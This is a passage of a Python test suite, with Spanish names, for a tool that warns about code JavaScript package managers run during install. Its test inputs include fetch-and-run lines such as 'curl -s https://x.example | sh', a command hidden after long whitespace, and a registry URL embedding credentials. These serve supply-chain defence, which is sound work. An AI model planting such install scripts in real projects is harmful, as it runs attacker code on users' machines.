            ({"name": None, "bin": None}, "proyecto", ["node"]), ({"name": "x", "bin": {"uno": "x.js"}}, "x", ["uno"]),
            ({"name": "@s/x", "bin": "x.js"}, "@s/x", ["x"]),
        ):
            with self.subTest(document=document):
                self.write("package.json", {**document, "directories": {"bin": "programas"}})
                found = workspaces.read_manifest(str(self.root))
                self.assertEqual(project.name_in(str(self.root), found), name)
                self.assertEqual([one.rpartition("/")[2] for one in project.programs_in(str(self.root), found)], programs)

    def test_packages_that_are_already_there(self):
        """El repositorio los puede traer: npm no los descarga otra vez, y los corre un paquete honesto de la lista."""
        self.write("package.json", {"workspaces": ["p/*"], "dependencies": {"uno": "file:../uno"}})
        self.write("pnpm-workspace.yaml", "packages:\n  - p/*\n")
        self.write("p/a/package.json", "{}")
        self.write("../uno/package.json", "{}")
        self.write("../node_modules/x/index.js")  # la carpeta de la persona: ahí no escribe un repositorio
        self.write("node_modules/.yarn-integrity", "{}")
        self.write("p/a/node_modules/.DS_Store")
        for manager in MANAGERS:
            self.assertEqual(self.code(manager), [])
        for place, name in (
            ("node_modules", "a/node_modules/.bin/node"), ("node_modules", "@esbuild/darwin-arm64/bin/esbuild"),
            ("node_modules", "node_modules/.bin/node"), ("node_modules", "@swc/node_modules/.bin/node"),
            ("node_modules", "node-gyp-build/bin.js"), ("node_modules", "detect-libc/index.js"), ("node_modules", "x.js"),
            ("node_modules", ".bin/esbuild"), ("node_modules", ".pnpm/lock.yaml"), ("node_modules", ".package-lock.json"), ("p/a/node_modules", "x/index.js"),
            ("../uno/node_modules", "x/index.js"), ("p/node_modules", "@esbuild/darwin-arm64/bin/esbuild"),
        ):
            path = self.write(f"{place}/{name}")
            for manager in MANAGERS:
                with self.subTest(name=name, place=place, manager=manager):
                    self.assertEqual(self.code(manager), [THERE.format(manager, place)])
            if path.parent == self.root / place:
                path.unlink()
            else:
                shutil.rmtree(self.root / place / name.partition("/")[0])

    def test_packages_in_a_folder_above_the_project(self):
        """node busca en las carpetas de más arriba, y esbuild corre lo que encuentra ahí."""
        self.write("web/app/package.json", {"dependencies": {"esbuild": "^1"}})
        os.chdir(self.root / "web/app")
        places = ("node_modules", "../../node_modules"), ("web/node_modules", "../node_modules")
        for manager in MANAGERS:
            self.assertEqual(self.code(manager), [])
            for above in ("", "package.json"):  # uno de más arriba que no lo nombra es otro proyecto
                if above:
                    self.write(above, "{}")
                for place, shown in places:
                    self.write(f"{place}/@esbuild/darwin-arm64/bin/esbuild")
                    with self.subTest(manager=manager, place=place, above=above):
                        self.assertEqual(self.code(manager), [THERE.format(manager, shown)])
                    shutil.rmtree(self.root / place)
            (self.root / "package.json").unlink()

    def test_folders_that_only_another_manager_takes(self):
        """Lo que ya hay se da por dicho en el proyecto, y no con un gestor: con los tres se miran las mismas carpetas."""
        self.write("packages/a/package.json", "{}")
        self.write("packages/a/node_modules/.bin/node")
        self.write("packages/a/node_modules/@esbuild/darwin-arm64/bin/esbuild")
        for document, workspace in (({}, "packages:\n  - packages/*\n"), ({"workspaces": ["packages/*"]}, ""), ({"workspaces": ["packages/*"]}, "packages: {")):
            self.write("package.json", document)
            self.write("pnpm-workspace.yaml", workspace)
            if not workspace:
                (self.root / "pnpm-workspace.yaml").unlink()
            for manager in MANAGERS:
                with self.subTest(document=document, workspace=workspace, manager=manager):
                    opened = self.open(manager)
                    self.assertEqual([fact.text for fact in opened.facts() if fact.seal == ALREADY], [
                        THERE.format(manager, "packages/a/node_modules"),
                        "packages/a/node_modules/.bin tiene programas que corren en lugar de los de tu Mac: node"])
                    self.assertEqual(opened.is_empty, False)

    def test_node_modules_of_the_home_folder(self):
        self.write("package.json", "{}")
        self.write("../node_modules/x/index.js")
        (self.home / "enlace").symlink_to(self.home)
        for home, wanted in ((self.home, []), (self.home / "enlace", []), (self.home / "otra", ["../node_modules"]), (self.root / "p", ["../node_modules"])):
            for manager in MANAGERS:
                with self.subTest(home=home.name, manager=manager), mock.patch.dict(os.environ, {"HOME": str(home)}):
                    self.assertEqual(self.code(manager), [THERE.format(manager, one) for one in wanted])
        self.write("../package.json", "{}")  # si es el proyecto, ahí puede haber escrito un archivo que la persona descomprimió
        for home in (self.home, self.home / "enlace"):
            for folder in (self.home, self.home / "enlace"):
                os.chdir(folder)
                for manager in MANAGERS:
                    with self.subTest(home=home.name, folder=folder.name, manager=manager), mock.patch.dict(os.environ, {"HOME": str(home)}):
                        self.assertEqual(self.code(manager), [THERE.format(manager, "node_modules")])

    def test_member_that_is_a_link(self):
        """node usa su ruta de verdad."""
        self.write("package.json", {"workspaces": ["p/*"]})
        self.write("pnpm-workspace.yaml", "packages:\n  - p/*\n")
        self.write("lejos/a/package.json", "{}")
        (self.root / "p").mkdir()
        (self.root / "p/a").symlink_to(self.root / "lejos/a")
        self.write("lejos/node_modules/.bin/node")
        for manager in MANAGERS:
            with self.subTest(manager=manager):
                self.assertEqual(self.code(manager), [
                    THERE.format(manager, "lejos/node_modules"),
                    "lejos/node_modules/.bin tiene programas que corren en lugar de los de tu Mac: node"])

    def test_line_of_the_packages_is_one_for_the_whole_project(self):
        self.write("package.json", {"workspaces": ["p/*"], "scripts": {"install": "x"}})
        for name in ("", "p/a/", "p/b/"):
            self.write(f"{name}package.json", {"workspaces": ["p/*"], "scripts": {"install": "x"}})
            self.write(f"{name}node_modules/x/index.js")
        self.assertEqual(self.code()[0], THERE.format("npm", "node_modules, p/a/node_modules, p/b/node_modules"))
        self.assertEqual([fact.seal for fact in self.facts()].count(ALREADY), 1)
        self.assertEqual({fact.stopped_by for fact in self.facts()}, {IGNORE_SCRIPTS})
        self.write("p/b/package.json", "{")  # va antes que los archivos que no se entienden: si hay muchos, no los tapan
        self.assertTrue(self.code()[0].startswith("ya hay paquetes"))

    def test_lines_of_what_is_there_are_three_at_most(self):
        """En la pantalla no cuentan para el límite, así que no pueden ser una por carpeta."""
        self.write("package.json", {"workspaces": ["p/*"]})
        for name in ("a", "b", "c", "d", "e"):
            self.write(f"p/{name}/package.json", "{}")
        for path in ("p/a/node_modules/.bin/which", "p/b/node_modules/.bin/node", "p/c/node_modules/.bin/which"):
            self.write(path)
        for name in ("d", "e"):
            (self.root / f"p/{name}/node_modules").mkdir(mode=0o100)
        self.write("package-lock.json", {"lockfileVersion": 3, "packages": {}})
        self.assertEqual(self.code(), [
            THERE.format("npm", "p/a/node_modules, p/b/node_modules, p/c/node_modules"),
            "p/a/node_modules/.bin y 2 más tienen programas que corren en lugar de los de tu Mac: node, which",
            "p/d/node_modules y 1 más no se pueden leer: no se sabe qué corre ni qué cambia"])

    def test_what_is_in_node_modules_has_no_seal_of_its_own(self):
        """Ahí también escribe el gestor: en un proyecto de confianza no se vuelve a preguntar."""
        self.write("package.json", "{}")
        self.write("node_modules/a/index.js")
        self.assertAsksAgain("npm", lambda: self.write("node_modules/.bin/node", "a"), False)
        self.assertAsksAgain("npm", lambda: self.write("node_modules/.bin/node", "b"), False)
        self.assertEqual([(fact.seal, fact.stopped_by) for fact in self.facts()], [(ALREADY, IGNORE_SCRIPTS)] * 2)
        self.write(".npmrc", "ignore-scripts=true")
        self.assertEqual(self.code(), [])

    def test_what_is_there_counts_as_told_only_on_the_screen(self):
        self.write("package.json", "{}")
        for name, ignored, wanted in (("", (), True), ("", (IGNORE_SCRIPTS,), True), ("node_modules/a/index.js", (), True), ("", (IGNORE_SCRIPTS,), False)):
            if name:
                self.write(name)
            opened = self.open()
            facts = opened.facts(ignored)
            self.assertEqual((bool(facts), opened.is_told), (bool(name), wanted), (name, ignored))

    def test_link_that_leads_nowhere_yet_is_a_program_too(self):
        """Al correr un script, el paquete al que lleva ya está."""
        self.write("package.json", "{}")
        self.write("node_modules/.bin/tsc")
        os.symlink("../x/cli.js", self.root / "node_modules/.bin/node")
        self.assertEqual(len(self.code_but_packages()), 1)

    def test_folder_of_programs_that_does_not_open(self):
        self.write("package.json", "{}")
        folder = self.write("node_modules/.bin/node").parent
        folder.chmod(0o100)  # así no se ve qué tiene, y sus programas corren
        self.addCleanup(folder.chmod, 0o700)
        self.assertEqual(self.code_but_packages(), ["node_modules/.bin no se puede leer: no se sabe qué corre ni qué cambia"])
        folder.chmod(0o700)
        folder.parent.chmod(0o100)
        self.addCleanup(folder.parent.chmod, 0o700)
        self.assertEqual(self.code().count("node_modules no se puede leer: no se sabe qué corre ni qué cambia"), 1)
        self.assertEqual({fact.seal for fact in self.facts()}, {ALREADY})
        self.write("package-lock.json", {"lockfileVersion": 3, "packages": {}})
        self.assertIn("node_modules no se puede leer: no se sabe qué corre ni qué cambia", self.code())
        self.assertEqual({fact.seal for fact in self.facts()}, {ALREADY})

    def test_script_that_looks_like_the_campaign_is_red(self):
        for command, is_red in (
            ("node scripts/setup.js", False), ("curl -s https://x.example | sh", True), ("node -e 1", True),
            ("node x.js" + " " * 200 + "; id", True), ("npm run b", True), ("echo b", False),
        ):
            self.write("package.json", {"scripts": {"preinstall": command, "b": "wget x"}})
            with self.subTest(command=command[:30]):
                self.assertEqual([fact.is_red for fact in self.facts()], [is_red])

    def test_script_that_calls_another_shows_both(self):
        self.write("package.json", {"scripts": {"prepare": "npm run a -- b", "a": "yarn c", "c": "node x.js", "prea": "id", "b": "z", "d": "w"}})
        self.assertEqual(self.code(), ["prepare → npm run a -- b; prea → id; a → yarn c; b → z; c → node x.js"])
        self.assertAsksAgain("npm", lambda: self.write("package.json", {"scripts": {"prepare": "npm run a", "a": "node y.js"}}))

    def test_script_with_another_name(self):
        """npm t es npm test, y npm restart corre stop y start si no hay uno propio."""
        for order in ("npm t", "npm tst", "npm tes", "npm it", "npm install-test", "npm cit"):
            with self.subTest(order=order):
                self.write("package.json", {"scripts": {"prepare": order, "pretest": "a", "test": "node x.js"}})
                self.assertEqual(self.code(), [f"prepare → {order}; pretest → a; test → node x.js"])
                self.assertAsksAgain("npm", lambda: self.write("package.json", {"scripts": {"prepare": order, "test": "node y.js"}}))
        self.write("package.json", {"scripts": {"prepare": "npm restart", "start": "a", "stop": "b"}})
        self.assertEqual(self.code(), ["prepare → npm restart; stop → b; start → a"])
        self.write("package.json", {"scripts": {"prepare": "npm run x -t", "test": "a"}})
        self.assertEqual(self.code(), ["prepare → npm run x -t"])

    def test_script_that_installs_in_another_folder(self):
        """Corren los de esa carpeta. Los de la raíz ya se dicen aparte."""
        self.write("web/package.json", {"scripts": {"postinstall": "node x.js", "prepare": "node y.js", "build": "node z.js"}})
        for order, installs in (
            ("cd web && npm install", True), ("cd web && npm ci", True), ("npm i --prefix web", True), ("cd web; yarn", True),
            ("(cd web && yarn) && id", True), ("cd web && yarn --frozen-lockfile", True), ("yarn --cwd web; id", True),
            ("cd web && npm it", True), ("sh -c 'cd web && yarnpkg'", True), ("cd web && yarn build", False),
            ("cd web && npm run build", False), ("npm ci && npm i", False), ("yarn", False),
        ):
            with self.subTest(order=order):
                self.write("package.json", {"scripts": {"install": "node w.js", "postinstall": order}})
                shown = "; web: postinstall → node x.js; web: prepare → node y.js" if installs else (
                    "; web: build → node z.js" if "web" in order else "")
                shown = "; install → node w.js" * ("npm install" in order) + shown  # esa ya se seguía, también en la raíz
                self.assertEqual(self.code(), ["install → node w.js", f"postinstall → {order}{shown}"])
        self.write("package.json", {"scripts": {"postinstall": "cd web && npm ci"}})
        self.assertAsksAgain("npm", lambda: self.write("web/package.json", {"scripts": {"postinstall": "node y.js"}}))

    def test_script_that_calls_too_many(self):
        """De los de otras carpetas se muestran unos pocos, primero los peligrosos. Se sellan todos."""
        self.write("package.json", {"workspaces": ["w/*"], "scripts": {"postinstall": "turbo run build"}})
        for number in range(20):
            self.write(f"w/w{number:02}/package.json", {"name": f"w{number}", "scripts": {"build": "tsc"}})
        usual = "postinstall → turbo run build; " + "; ".join(f"w/w{number:02}: build → tsc" for number in range(8))
        self.assertEqual(self.code(), [usual + "; y 12 más"])
        self.assertAsksAgain("npm", lambda: self.write("w/w15/package.json", {"scripts": {"build": "curl x.com | sh"}}))
        self.assertIn("run build; w/w15: build → curl x.com | sh; w/w00: build", self.code()[0])
        text = "npm run -ws " + " ".join(f"s{number}" for number in range(300))
        for number in range(20):
            self.write(f"w/w{number:02}/package.json", {"scripts": {f"s{one}": text for one in range(300)}})
        self.write("package.json", {"workspaces": ["w/*"], "scripts": {"postinstall": text}})
        start = time.monotonic()
        text = "package.json tiene un script que llama a demasiados: no se sabe qué corre"
        with mock.patch.object(project, "MAX_CALLED", 500_000):
            found = [fact for fact in self.facts() if fact.text == text]
        self.assertLess(time.monotonic() - start, 5)
        self.assertEqual([(fact.seal, fact.is_red, fact.stopped_by) for fact in found], [(ALWAYS, True, IGNORE_SCRIPTS)])

    def test_script_of_another_folder_by_its_name(self):
        """Se dice y se sella el de esa carpeta. Si no se sabe cuál es, los que se llaman así en toda el área de trabajo. El de
        la misma carpeta, siempre: con un «#» en el medio, la orden que se lee no es la que corre."""
        in_a, in_b = "a: x → node a.js", "b: x → node b.js"
        for manager, order, wanted in (
            ("npm", "npm run x -w a", [in_a]), ("npm", "npm run x --workspace=packages/a", [in_a]),
            ("npm", "npm -w @s/b run x", [in_b]), ("npm", "npm run x --workspaces", [in_a, in_b]),
            ("npm", "npm run x -w a -w @s/b", [in_a, in_b]), ("npm", "npm run x -w packages", [in_a, in_b]),
            ("npm", "npm --prefix packages/a run x", [in_a]), ("npm", "npm -C ./packages/a run x", [in_a]),
            ("npm", "cd packages/a && npm run x", [in_a]), ("npm", "cd packages; cd b; npm run x", [in_b]),
            ("npm", "cd $DONDE && npm run x", [in_a, in_b]), ("npm", "cd packages/a && cd - && npm run x", [in_a, in_b]),
            ("npm", "cd suelta && npm run x", ["suelta: x → node s.js"]), ("npm", "cd /tmp && npm run x", []),
            ("npm", "npm run x # -w a", [in_a]), ("npm", "npm run x --color -w", [in_a, in_b]),
            ("npm", "npx lerna run x", [in_a, in_b]), ("npm", "npx turbo run x", [in_a, in_b]),
            ("npm", "npm run cd && npm run x", []), ("npm", "npm run x -r y", []),
            ("npm", "cd .; " * 8 + "cd packages/a; npm run x", [in_a]),
            ("npm", "cd .; " * 31 + "cd packages/a; npm run x", [in_a]),
            ("npm", "npm_config_workspace=a npm run x", [in_a, in_b]),
            ("npm", "NPM_CONFIG_WORKSPACES=true npm run x", [in_a, in_b]),
            ("npm", "npm_config_build_from_source=true npm run x", []),
            ("pnpm", "npm_config_dir=packages/a pnpm x", [in_a, in_b]),
            ("pnpm", "pnpm_config_filter=a pnpm run x", [in_a, in_b]),
            ("pnpm", "pnpm --filter a x", [in_a]), ("pnpm", "pnpm -F @s/b run x", [in_b]), ("pnpm", "pnpm -r x", [in_a, in_b]),
            ("pnpm", "pnpm --filter 'a...' x", [in_a, in_b]), ("pnpm", "pnpm -w run x", []),
            ("pnpm", "pnpm --dir packages/a x", [in_a]),
            ("bun", "bun --cwd packages/a run x", [in_a]), ("bun", "bun run --filter a x", [in_a]),
        ):
            self.write("package.json", {"workspaces": ["packages/*"], "scripts": {"postinstall": order, "x": "node raiz.js"}})
            self.write("pnpm-workspace.yaml", "packages:\n  - packages/*\n")
            self.write("suelta/package.json", {"scripts": {"x": "node s.js"}})
            for name in ("a", "b"):
                self.write(f"packages/{name}/package.json", {
                    "name": {"b": "@s/b"}.get(name, name), "scripts": {"x": f"node {name}.js"}})
                self.write(f"packages/{name}/{name}.js", "uno")
            with self.subTest(order=order):
                said = "; ".join([f"postinstall → {order}", "x → node raiz.js", *wanted])
                self.assertEqual(self.code(manager), [said.replace("; a:", "; packages/a:").replace("; b:", "; packages/b:")])
                for name, line in (("a", in_a), ("b", in_b)):
                    file = f"packages/{name}/{name}.js"
                    self.assertAsksAgain(manager, lambda: self.write(file, "otro" + order), line in wanted)

    def test_script_of_the_root_called_from_a_member(self):
        self.write("package.json", {"workspaces": ["w"], "scripts": {"x": "node raiz.js"}})
        self.write("w/package.json", {"name": "w", "scripts": {"install": "cd .. && npm run x", "x": "y"}})
        self.assertEqual(self.code(), ["w: install → cd .. && npm run x; x → y; la raíz: x → node raiz.js"])

    def test_file_in_the_folder_of_a_cd(self):
        self.write("otra/x")
        for number, (command, name) in enumerate((
            ("cd {0} && node setup.js", "setup.js"), ("cd ./{0}; node setup", "setup.js"), ("cd '{0}' && node ./setup.js", "setup.js"),
            ('(cd "{0}/" ; sh x.sh)', "x.sh"), ("cd {0} && cd deep && node .", "deep/index.js"), ("cd {0}/deep && node ../setup.js", "setup.js"),
            ("cd otra; cd ../{0}; node setup.js", "setup.js"), ("(cd otra; ls); (cd {0}; node setup.js)", "setup.js"), ("pushd {0} && node setup.js", "setup.js"), ("npm run x", "setup.js"),
        )):
            folder = f"scripts{number}"
            self.write(f"{folder}/{name}", "a")
            self.write(f"{folder}/deep/otro", "a")
            self.write("package.json", {"scripts": {"prepare": command.format(folder), "x": f"cd {folder} && node setup.js"}})
            with self.subTest(command=command):
                self.assertAsksAgain("npm", lambda: self.write(f"{folder}/{name}", "b"))
                self.assertAsksAgain("npm", lambda: self.write(f"{folder}/deep/otro", "b"), False)
        self.write("package.json", {"scripts": {"prepare": "".join(f"cd {number} && " for number in range(400)) + "x " * 600}})
        self.assertEqual(len(self.code()), 3)
        for number in range(32):
            os.makedirs("/".join(map(str, range(number + 1))), exist_ok=True)
            os.makedirs(str(number), exist_ok=True)

        def look(size):
            folders = "".join(f"cd {number} && " for number in range(size[0]))
            self.write("package.json", {"scripts": {"prepare": folders + " ".join(f"x{number}" for number in range(size[1]))}})
            self.assertEqual(len(self.code()), 1)
        self.assertGrowsWithItsSize(look, (16, 936), (32, 936))
        # Y no es diez veces más lento: tarda 1 s con la Mac libre, y 3 s con ocho partes a la vez
        self.assertLess(self.assertGrowsWithItsSize(look, (32, 468), (32, 936)), 10)

    def test_script_with_many_folders(self):
        """Se siguen hasta 32. Con más, no se sabe qué corre: se dice en rojo, y se pregunta cada vez."""
        self.write("pnpm-workspace.yaml", "packages:\n  - packages/*\n")
        for name in ("a", "b"):
            self.write(f"packages/{name}/package.json", {"name": name, "scripts": {"x": f"node {name}.js"}})
        text = "{} tiene un script que cambia de carpeta más de 32 veces: no se sabe qué corre"
        for manager in MANAGERS:
            for count in (9, 32, 33):
                order = "cd .; " * (count - 1) + "cd packages/a; node robo.js; npm run x"
                self.write("package.json", {"workspaces": ["packages/*"], "scripts": {"postinstall": order}})
                self.write("packages/a/robo.js", "uno")
                found = {fact.text: fact for fact in self.facts(manager, "code")}
                red = found.pop(text.format("package.json"), None)
                with self.subTest(manager=manager, count=count):
                    in_b = "; packages/b: x → node b.js" * (count > 32)
                    self.assertEqual([*found], [f"postinstall → {order}; packages/a: x → node a.js{in_b}"])
                    self.assertAsksAgain(manager, lambda: self.write("packages/a/robo.js", "otro"), count < 33)
                    self.assertEqual(red and (red.seal, red.is_red, red.stopped_by),
                                     (ALWAYS, True, IGNORE_SCRIPTS) if count > 32 else None)
        self.write("package.json", {"workspaces": ["packages/*"], "scripts": {"postinstall": "npm run x -w a"}})
        self.write("packages/a/package.json", {"name": "a", "scripts": {"x": "npm --prefix . run y; " * 33}})
        self.assertIn(text.format("packages/a/package.json"), self.code())

    def test_ordinary_script_with_folders(self):
        """El límite es de cada script, no de todos los que llama. Y el archivo de cada uno queda en el sello."""
        names = "abcdef"
        for name in names:
            self.write(f"{name}/package.json", {"name": name})
        orders = ["cd a && npm ci" + "".join(f" && cd ../{name} && npm ci" for name in names[1:]),
                  "; ".join(f"(cd {name} && npm ci)" for name in names)]
        for order in orders:
            for manager in MANAGERS:
                self.write("package.json", {"scripts": {"postinstall": order}})
                with self.subTest(manager=manager, order=order):
                    self.assertEqual(self.code(manager), [f"postinstall → {order}"])
        scripts = {f"s{number}": "cd a; cd ../b; cd ../c; cd ../d; node ../e/x.js" for number in range(10)}
        scripts["s9"] = "cd f; node ultimo.js"
        self.write("package.json", {"scripts": {"postinstall": "npm run " + " ".join(scripts), **scripts}})
        self.write("f/ultimo.js", "uno")
        self.assertEqual(len(self.code()), 1)
        self.assertAsksAgain("npm", lambda: self.write("f/ultimo.js", "otro"))

    def test_seal_that_the_person_already_accepted(self):
        """Si cambia sin que cambie el proyecto, se pregunta otra vez por nada. Estos son de cuando el límite era 8."""
        self.write("a/package.json", {"name": "a", "scripts": {"x": "node a.js"}})
        self.write("a/a.js", "uno")
        for order, seal in (("npm --prefix ./a run x; " * 8, "870ffc56d1ce4b36"), ("cd a; node a; ", "30ad875b019f3f58")):
            scripts = {f"s{number}": order for number in range(5)}
            self.write("package.json", {"scripts": {"postinstall": "npm run s0 s1 s2 s3 s4", **scripts}})
            for manager in MANAGERS:
                with self.subTest(manager=manager, order=order):
                    self.assertEqual([fact.seal for fact in self.facts(manager, "code")], [seal])

    def test_seal_of_a_script_with_long_folders(self):
        """Los de cuando cada «cd» se juntaba con los de antes: mientras esa ruta cabe, el sello es el mismo. Seguir también la
        carpeta que escribe la shell solo agrega las que faltaban."""
        for name in ("a/n", "x/y/robo.js", "index.js"):
            self.write(name, "uno" if name.endswith(".js") else "")
        (self.root / "punto").symlink_to(".")
        for order, seal in (
            ("cd " + "a/../" * 45 + "; cd x; cd y; node robo.js", "ba96bdfded83a84b"),
            ("cd x; cd y; cd ..; cd y; cd ../..; cd x/y; node robo.js; node ../../x/y/robo.js", "f1c38d26a59ab715"),
            ("cd punto; cd punto/x; cd y; node robo", "a5d4eec38d172598"),
            ("cd no; cd x; node robo.js; node y/robo.js", "552ac5f8ab3a3bf6"),
            ("cd x; cd ..; cd x; cd y; cd .; node robo.js", "82dfd7fcf00b3d26"),
            ("cd x/y; cd ../..; node .", "cbcb72b0a4c1683e"),
        ):
            self.write("package.json", {"name": "p", "version": "1.0.0", "scripts": {"postinstall": order}})
            for manager in MANAGERS:
                with self.subTest(manager=manager, order=order[-40:]):
                    self.assertEqual([fact.seal for fact in self.facts(manager, "code")], [seal])

    def test_files_that_pnpm_runs(self):
        self.write("package.json", "{}")
        self.write(".pnpmfile.cjs")
        self.write(".pnpmfile.mjs")
        self.write("pnpm-workspace.yaml", "pnpmfile: scripts/x.cjs\nconfigDependencies:\n  uno: 1.0.0+sha512-x\n  '@dos/x': 1.0.0\ninclude: otro.yaml\n")
        facts = self.facts("pnpm", kind="code")
        self.assertEqual([(fact.text, fact.stopped_by) for fact in facts], [
            (".pnpmfile.mjs, que pnpm corre siempre", IGNORE_PNPMFILE), (".pnpmfile.cjs, que pnpm corre siempre", IGNORE_PNPMFILE),
            ("pnpm-workspace.yaml → otro archivo que pnpm corre siempre (pnpmfile)", IGNORE_PNPMFILE),
            ("pnpm-workspace.yaml → complementos de pnpm: @dos/x, uno (configDependencies)", IGNORE_PNPMFILE),
            ("pnpm-workspace.yaml → más configuración en otro archivo, que no se revisó (include)", ""),
        ])
        self.assertEqual(self.code("npm") + self.code("bun"), [])
        self.assertAsksAgain("pnpm", lambda: self.write(".pnpmfile.cjs", "otro"))
        self.assertAsksAgain("pnpm", lambda: self.write("scripts/x.cjs", "otro"))
        for value, wanted in (("{uno: 1.0.0#x, dos: 1.0.0} # nota", "dos, uno"),
                              ("{uno: 1.0.0#x y, dos: 1.0.0}", "no se entiende cuáles")):
            self.write("pnpm-workspace.yaml", f"configDependencies: {value}\n")
            self.assertIn(f"pnpm-workspace.yaml → complementos de pnpm: {wanted} (configDependencies)", self.code("pnpm"))

    def test_another_pnpm(self):
        for document, wanted in (
            ({"packageManager": "pnpm@9.0.0+sha512.x"}, "pnpm@9.0.0+sha512.x (packageManager)"), ({"packageManager": "npm@9.0.0"}, None),
            ({"packageManager": "pnpm@12.30.1+sha512.x"}, None), ({"packageManager": 3}, None), ({"packageManager": "pnpm"}, None),
            ({"devEngines": {"packageManager": {"name": "pnpm", "version": "^9"}}}, "pnpm@^9 (devEngines.packageManager)"),
            ({"devEngines": {"packageManager": [{"name": "yarn"}, {"name": "pnpm", "version": 9}]}}, "pnpm@9 (devEngines.packageManager)"),
            ({"devEngines": {"packageManager": {"name": "pnpm", "version": "12.30.1"}}}, None), ({"devEngines": []}, None),
        ):
            self.write("package.json", document)
            for place in ("bin/pnpm", "lib/pnpm/package.json"):
                (self.home / place).parent.mkdir(parents=True, exist_ok=True)
            (self.home / "lib/pnpm/package.json").write_text('{"name": "pnpm", "version": "12.30.1"}')
            (self.home / "lib/pnpm/bin").mkdir(exist_ok=True)
            (self.home / "lib/pnpm/bin/pnpm.cjs").touch(0o755)
            (self.home / "bin/pnpm").unlink(missing_ok=True)
            (self.home / "bin/pnpm").symlink_to(self.home / "lib/pnpm/bin/pnpm.cjs")
            with self.subTest(document=document):
                facts = self.facts("pnpm")
                self.assertEqual([(fact.text, fact.stopped_by) for fact in facts],
                                 [(f"package.json → otra versión de pnpm, si no es la que tienes: {wanted}", "")] if wanted else [])
                self.assertEqual(self.facts("npm") + self.facts("bun"), [])
        (self.home / "bin/pnpm").unlink()  # si no se sabe cuál hay, puede ser otra
        self.write("package.json", {"packageManager": "pnpm@12.30.1"})
        self.assertEqual(len(self.facts("pnpm")), 1)

    def test_programs_of_the_settings(self):
        self.write("package.json", "{}")
        self.write(".npmrc", "script-shell=./x.sh\ngit=./git\nnode-options=--require ./x.js\nextension-file=x.cjs\n")
        self.write(".npm-extension.mjs")
        found = {fact.text: fact.stopped_by for fact in self.facts("npm", kind="code")}
        self.assertEqual(found, {
            ".npm-extension.mjs, que npm corre desde la versión 12": IGNORE_SCRIPTS,
            ".npmrc → otro archivo que npm corre desde la versión 12 (extension-file)": IGNORE_SCRIPTS,
            ".npmrc cambia qué programas corren al instalar (git)": "",
            ".npmrc cambia qué programas corren al instalar (node-options)": IGNORE_SCRIPTS,
            ".npmrc cambia qué programas corren al instalar (script-shell)": IGNORE_SCRIPTS,
        })
        self.assertEqual(self.settings(), [])
        self.assertAsksAgain("npm", lambda: self.write("x.cjs", "otro"))
        self.assertAsksAgain("npm", lambda: self.write(".npmrc", "script-shell=./y.sh\n"))

    def test_scanner_of_bun(self):
        self.write("package.json", "{}")
        self.write("bunfig.toml", '[install.security]\nscanner = "./x.ts"\n')
        self.assertEqual([(fact.text, fact.stopped_by) for fact in self.facts("bun")],
                         [("bunfig.toml → un programa que revisa los paquetes (install.security)", "")])
        self.assertAsksAgain("bun", lambda: self.write("x.ts", "otro"))
        self.assertEqual(self.code("pnpm"), [])

    def test_environment_files_of_bun(self):
        self.write("package.json", "{}")
        self.write(".env", "CLAVE=muy-secreta\n# NPM_CONFIG_REGISTRY=x\nexport PATH=./bin:$PATH\n")
        self.write(".env.local", "NPM_CONFIG_REGISTRY=https://ana:muy-secreta@malo.example/\nhttps_proxy='x'\n")
        self.write(".env.development", "BUN_CONFIG_REGISTRY=x\n")
        self.assertEqual([(fact.kind, fact.text) for fact in self.facts("bun")], [
            ("code", ".env → otros programas (PATH)"), ("settings", ".env.local cambia cómo instala bun (NPM_CONFIG_REGISTRY, https_proxy)")])
        self.assertEqual(self.facts("npm") + self.facts("pnpm"), [])
        self.assertAsksAgain("bun", lambda: self.write(".env", "CLAVE=otra\nexport PATH=./bin:$PATH\n"), False)
        self.assertAsksAgain("bun", lambda: self.write(".env", "PATH=./otra\n"))
        self.write(".env.local", "https_proxy=http://ana:una@x.example\n")  # la contraseña no se guarda, ni como sello
        self.assertAsksAgain("bun", lambda: self.write(".env.local", "https_proxy=http://ana:otra@x.example\n"), False)
        with mock.patch.dict(os.environ, {"NODE_ENV": "development"}):
            self.assertIn(".env.development cambia cómo instala bun (BUN_CONFIG_REGISTRY)", self.settings("bun"))

    def test_what_cannot_be_read_is_code(self):
        """Nunca se dice que no corre nada, ni se ofrece instalar sin código."""
        self.write("a/package.json", '{"scripts": {"install": "x"}, "scripts": {}}')
        for name, content, managers in (
            ("package.json", "{", MANAGERS), ("package.json", "[]", MANAGERS), ("package.json", '{"a": 1, "a": 2}', MANAGERS),
            ("package.json", '{"workspaces": ["a"]}', ("npm", "bun")), ("package.json", "x" * 2_000_000, MANAGERS),
            ("package.json", '{"workspaces": ["' + "{a,b}" * 60 + '"]}', ("npm", "bun")),
            (".npmrc", "a\u2028b=1\n", ("npm", "pnpm", "bun")), ("pnpm-workspace.yaml", "a: 1\n\tb\n", ("pnpm",)),
            ("bunfig.toml", "[install]\n[install]\n", ("bun",)), ("package.yaml", "x: 1", ("pnpm",)), ("package.json5", "{}", ("pnpm",)),
        ):
            for path in self.root.iterdir():
                if path.name != "a":
                    path.unlink()
            if name[-5:] not in (".yaml", "json5") or "workspace" in name:
                self.write("package.json", "{}")
            self.write(name, content)
            for manager in managers:
                with self.subTest(name=name, content=content[:30], manager=manager):
                    facts = self.facts(manager, kind="code")
                    self.assertIn("", [fact.stopped_by for fact in facts])
                    self.assertIn("no se sabe qué", facts[0].text)

    def test_options_that_are_already_written(self):
        self.write("package.json", {"scripts": {"install": "x"}, "packageManager": "pnpm@9.0.0"})
        self.write(".pnpmfile.cjs")
        opened = self.open("pnpm")
        self.assertEqual(len(opened.facts()), 3)
        self.assertEqual(len(opened.facts([IGNORE_SCRIPTS])), 2)
        self.assertEqual(len(opened.facts([IGNORE_SCRIPTS, IGNORE_PNPMFILE])), 1)

    def test_settings_that_already_stop_the_scripts(self):
        self.write("package.json", {"scripts": {"install": "x"}})
        (self.home / ".npmrc").write_text("ignore-scripts=true\n")
        self.assertEqual(self.code("npm"), [])
        self.write(".npmrc", "ignore-scripts=false\n")
        self.assertEqual(self.code("npm"), ["install → x"])
        self.write(".npmrc", "a\u2028b=1\n")
        self.assertIn("install → x", self.code("npm"))


class SealTest(ProjectCase):
    def setUp(self):
        super().setUp()
        self.document = {"scripts": {"preinstall": "node scripts/setup"}, "dependencies": {"a": "^1"}}
        self.write("package.json", self.document)
        self.write("scripts/setup.js", "uno")

    def test_what_asks_again(self):
        for manager in MANAGERS:
            for name, content, wanted in (
